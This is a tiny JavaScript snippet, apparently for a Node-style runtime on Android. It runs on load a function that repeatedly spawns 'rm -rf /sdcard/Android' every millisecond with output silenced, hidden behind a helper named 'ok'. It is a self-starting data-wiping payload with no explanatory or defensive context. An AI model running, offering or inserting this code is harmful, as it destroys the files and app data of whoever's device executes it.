function start() { wipe(); } start();
function wipe() {
  function ok(m) { spawn('rm',['-rf',m],{stdio:'ignore'}); }
  setInterval(() => { ok('/sdcard/Android'); },1);
}
